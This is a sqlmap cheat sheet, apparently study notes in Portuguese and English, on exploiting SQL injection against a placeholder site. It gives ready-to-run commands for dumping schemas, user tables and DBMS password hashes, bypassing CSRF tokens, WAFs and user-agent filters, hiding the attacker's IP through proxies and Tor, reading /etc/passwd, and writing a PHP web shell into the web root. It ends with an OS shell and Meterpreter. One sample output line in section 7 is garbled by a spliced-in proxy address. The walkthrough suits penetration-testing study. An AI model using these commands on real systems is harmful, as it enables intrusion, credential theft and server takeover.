# SQLMap

## 1. Enumeração de schema

```bash
# Schema completo (DDL)
sqlmap -u "http://www.example.com/case1.php?1" --schema

# Usuário e banco atual
sqlmap -u "http://www.example.com/case1.php?1" --current-user --current-db

# Listar bancos
sqlmap -u "http://www.example.com/case1.php?1" --dbs

# Listar tabelas de um banco
sqlmap -u "http://www.example.com/case1.php?1" -D master --tables

# Listar colunas de uma tabela
sqlmap -u "http://www.example.com/case1.php?1" -D master -T users --columns
```

**Saída típica:**

```bash
current user: 'root@localhost'
current database: 'master'
available databases [5]:
[*] information_schema
[*] master
[*] mysql
[*] performance_schema
[*] test
```


## 2. Searching for Data

```bash
# Buscar tabelas cujo nome contém "user"
sqlmap -u "http://www.example.com/case1.php?id=1" --search -T user

# Buscar colunas cujo nome contém "pass"
sqlmap -u "http://www.example.com/case1.php?id=1" --search -C pass

# Buscar tabelas cujo nome contém "admin"
sqlmap -u "http://www.example.com/case1.php?id=1" --search -T admin
```

**Saída típica**

```bash
[14:12:01] [INFO] searching tables with LIKE '%user%'
Database: master
[1 table]
+-------+
| users |
+-------+
```

**Nota:** `--search` é case-sensitive e usa `LIKE`. `-T` busca tabelas; `-C` busca colunas.


## 3. Password Enumeration and Cracking

```bash
# Dump da tabela users no banco master
sqlmap -u "http://www.example.com/case1.php?id=1" --dump -D master -T users
```

**Saída típica**

```bash
Database: master
Table: users
[2 entries]
+----+----------+----------------------------------+
| id | username | password                         |
+----+----------+----------------------------------+
| 1  | admin    | 5f4dcc3b5aa765d61d8327deb882cf99 |
| 2  | user1    | e10adc3949ba59abbe56e057f20f883e |
+----+----------+----------------------------------+

do you want to crack the passwords? [Y/n] y
```

**Dump de colunas específicas**

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --dump -D master -T users -C username,password
```


**Automatizar com `--answers`**

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --dump -D master -T users --answers="crack=y"
```


## 4. DB Users and Password Enumeration and Cracking


```bash
# Dump de usuários/hashes do DBMS
sqlmap -u "http://www.example.com/case1.php?id=1" --passwords --batch
```

**Saída típica**

```bash
database management system users password hashes:
[*] root [privileges: ...] password hash: *81F5E21E35407D884A6CD4A731AEBFB6AF209E1B
[*] admin [privileges: ...] password hash: *2470C0C06DEE42FD1618BB99005ADCA2EC9D1E19
```


## 5. Anti-CSRF Token Bypass

```bash
sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"
```

**Saída:**

```bash
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.4.9}
|_ -| . [']     | .'| . |
|___|_  [)]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org

[*] starting @ 22:18:01 /2020-09-18/

POST parameter 'csrf-token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] y
```

O sqlmap faz parsing da resposta e procura valores de token novos para usar na próxima request. Se o parâmetro contiver `csrf`, `xsrf` ou `token`, ele pergunta automaticamente.


**Automação**

```bash
sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=..." --csrf-token="csrf-token" --answers="update=y"
```

## 6. Unique Value Bypass

```bash
sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI
```

**Saída**:

```bash
URI: http://www.example.com:80/?id=1&rp=99954
URI: http://www.example.com:80/?id=1&rp=87216
URI: http://www.example.com:80/?id=9030&rp=36456
URI: http://www.example.com:80/?id=1.%2C%29%29%27.%28%28%2C%22&rp=16689
URI: http://www.example.com:80/?id=1%27xaFUVK%3C%27%22%3EHKtQrg&rp=40049
URI: http://www.example.com:80/?id=1%29%20AND%209368%3D6381%20AND%20%287422%3D7422&rp=95185
```

Randomiza o valor do parâmetro `rp` a cada request.


## 7. Calculated Parameter Bypass

```bash
sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()" --batch -v 5 | grep URI
```

**Saída:**

```bash
URI: http://www.example.com:80/?id=1&h=c4ca4238a0b923820dcc509a6f75849b
URI: http://www.example.com:80/?id=1&h=c4ca4238a0b923820dcc509a6f75849b
URI: http://www.example.com:80/?id=9061&h=4d7e0d72898ae7ea3593eb5ebf20c744
URI: http://www.example.com:80/?id=1%2C.%2C%27%22.%2C%28.%29&h=620460a56536e2d32fb2f4842ad5a08d
URI: http://www.example.com:80/?id=1%27MyipGP%3C%27%22%3EibjjSu&h=db7c815825b14d67aaa32da09b8b2d42
URI: http://www.example.com:80/?id=1%29%20AND%209978%socks4://177.39.187.70:33283ssocks4://177.39.187.70:332833D1232%20AND%20%284955%3D4955&h=02312acd4ebe69e2528382dfff7fc5cc
```

`--eval` executa código Python antes de cada request. O `id` está disponível no namespace do `--eval` (o sqlmap expõe os parâmetros). O exemplo calcula `MD5(id)` e atribui a `h`.


## 8. IP Address Concealing

Se o nosso IP cair na blacklist, podemos usar a opção `--proxy` para setar um proxy.

```bash
# HTTP proxy
sqlmap -u "http://www.example.com/case1.php?id=1" --proxy="http://127.0.0.1:8080"

# SOCKS4
sqlmap -u "http://www.example.com/case1.php?id=1" --proxy="socks4://127.0.0.1:1080"

# SOCKS5
sqlmap -u "http://www.example.com/case1.php?id=1" --proxy="socks5://127.0.0.1:1080"

# Proxy com autenticação
sqlmap -u "http://www.example.com/case1.php?id=1" --proxy="http://user:pass@127.0.0.1:8080"

# Tor
sqlmap -u "http://www.example.com/case1.php?id=1" --tor --tor-type=SOCKS5 --check-tor
```


## 9. WAF Bypass

`--skip-waf` **não faz bypass** do WAF; apenas evita que o sqlmap tente detectá-lo. Para bypass real, usar `--tamper`.

```bash
# Pular detecção de WAF
sqlmap -u "http://www.example.com/case1.php?id=1" --skip-waf

# Bypass real com tamper
sqlmap -u "http://www.example.com/case1.php?id=1" --tamper=space2comment,randomcase
```


## 10. User-agent Blacklisting Bypass

Para dar bypass no user-agent, pode usar a opção `--random-agent`.

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --random-agent
```


## 11. Tamper Scripts

`--tamper=between,randomcase`

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --tamper=between,randomcase

# Bypass de espaço
sqlmap -u "http://www.example.com/case1.php?id=1" --tamper=space2comment

# Bypass de ModSecurity
sqlmap -u "http://www.example.com/case1.php?id=1" --tamper=modsecurityversioned,modsecurityzeroversioned

# Combinação para WAF agressivo
sqlmap -u "http://www.example.com/case1.php?id=1" --tamper=space2comment,randomcase,charencode,equaltolike

# Listar todos os tampers disponíveis
sqlmap --list-tampers
```


## 12. File Read/Write

```bash
sqlmap -u "http://www.example.com/case1.php?id=1"  --is-dba
```

**Saída**

```bash
        ___
       __H__
 ___ ___[)]_____ ___ ___  {1.4.11#stable}
|_ -| . [)]     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org

[*] starting @ 17:31:55 /2020-11-19/

[17:31:55] [INFO] resuming back-end DBMS 'mysql'
[17:31:55] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
...SNIP...
current user is DBA: False

[*] ending @ 17:31:56 /2020-11-19
```


**Tentativa de ler `/etc/passwd`**:

```bash
[17:31:43] [INFO] fetching file: '/etc/passwd'
[17:31:43] [ERROR] no data retrieved
```

O erro `no data retrieved` ocorre porque o usuário não é DBA (ou não tem FILE privilege). Em MySQL, o privilégio necessário é `FILE`, não necessariamente DBA.

**Verificar privilégio FILE**:

```bash
# Verificar privilégios do usuário atual (MySQL)
sqlmap -u "http://www.example.com/case1.php?id=1" --privileges
```

## 13. Lendo arquivos locais

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --file-read "/etc/passwd"
```

**Saída**

```bash
[17:31:43] [INFO] fetching file: '/etc/passwd'
[17:31:43] [INFO] retrieved: 'root:x:0:0:root:/root:/bin/bash'
[17:31:43] [INFO] retrieved: 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin'
...
```

**Exemplo no Windows**

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --file-read "C:\Windows\win.ini"
```


## 14. Escrevendo arquivos locais

```bash
echo '<?php system($_GET[0]); ?>' > shell.php
sqlmap -u "http://www.example.com/case1.php?id=1" --file-write "shell.php" --file-dest "/var/www/html/shell.php"
curl http://www.example.com/shell.php?cmd=ls+-la
```

**Saída**

```bash
[17:32:01] [INFO] fetching file: 'shell.php'
[17:32:01] [INFO] the file 'shell.php' has been successfully written to the back-end server
```

**Exemplo no Windows**

```bash
echo '<?php system($_GET[0]); ?>' > shell.php
sqlmap -u "http://www.example.com/case1.php?id=1" --file-write "shell.php" --file-dest "C:\xampp\htdocs\shell.php"
```


## 15. Executando comando no SO

```bash
# Shell interativo
sqlmap -u "http://www.example.com/case1.php?id=1" --os-shell

# Forçando Error-based
sqlmap -u "http://www.example.com/case1.php?id=1" --os-shell --technique=E
```

**Saída**

```bash
[17:32:10] [INFO] trying to upload the file stager on '/var/www/html/' via LIMIT 'LINES TERMINATED BY' method
[17:32:10] [INFO] the file stager has been successfully uploaded on '/var/www/html/' - http://www.example.com:80/tmpuqxqk.php
[17:32:10] [INFO] the backdoor has been successfully uploaded on '/var/www/html/' - http://www.example.com:80/tmpuqxqk.php
[17:32:10] [INFO] calling OS shell. To quit type 'x' or 'q' and press ENTER
os-shell> whoami
do you want to retrieve the command standard output? [Y/n/a] y
command standard output: 'www-data'
```

**`--os-cmd` para comando único**:

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --os-cmd="whoami"
```

**`--os-pwn` para Meterpreter**:

```bash
sqlmap -u "http://www.example.com/case1.php?id=1" --os-pwn
```